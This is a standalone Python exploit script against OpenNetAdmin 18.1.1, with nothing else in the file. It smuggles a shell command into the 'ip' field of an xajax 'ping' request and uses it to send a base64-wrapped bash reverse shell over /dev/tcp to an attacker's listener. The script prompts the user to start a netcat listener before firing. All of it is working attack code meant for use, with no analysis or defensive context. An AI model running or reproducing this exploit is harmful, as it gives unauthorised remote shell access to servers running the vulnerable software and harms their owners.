#!/usr/bin/env python3
# OpenNetAdmin 18.1.1 - single-shot reverse shell trigger
# Usage: ./ona_revshell.py <target_url> <lhost> <lport>

import sys
import base64
import urllib.parse
import urllib.request

def send(url, cmd):
    # base64 the payload so no special chars break the xajax POST body
    b64 = base64.b64encode(cmd.encode()).decode()
    wrapped = f'echo "BEGIN";echo {b64}|base64 -d|bash;echo "END"'
    args = [
        ("xajax", "window_submit"),
        ("xajaxr", "1574117726710"),
        ("xajaxargs[]", "tooltips"),
        ("xajaxargs[]", f"ip=>;{wrapped}"),
        ("xajaxargs[]", "ping"),
    ]
    data = urllib.parse.urlencode(args).encode()
    req = urllib.request.Request(url, data=data)
    try:
        resp = urllib.request.urlopen(req, timeout=10).read().decode(errors="ignore")
    except Exception as e:
        print(f"[!] request failed: {e}")
        return
    # pull output between BEGIN/END markers
    if "BEGIN" in resp and "END" in resp:
        print(resp.split("BEGIN", 1)[1].split("END", 1)[0].strip())

def main():
    if len(sys.argv) != 4:
        print(f"Usage: {sys.argv[0]} <target_url> <lhost> <lport>")
        sys.exit(1)

    url, lhost, lport = sys.argv[1], sys.argv[2], sys.argv[3]
    revshell = f"bash -i >& /dev/tcp/{lhost}/{lport} 0>&1"

    print(f"[*] Target : {url}")
    print(f"[*] Listener: {lhost}:{lport}")
    print(f"[*] Start your listener first:  sudo nc -lvnp {lport}")
    input("[*] Press Enter once your listener is running... ")
    print("[*] Firing reverse shell...")
    send(url, revshell)
    print("[*] Payload sent. Check your listener.")

if __name__ == "__main__":
    main()
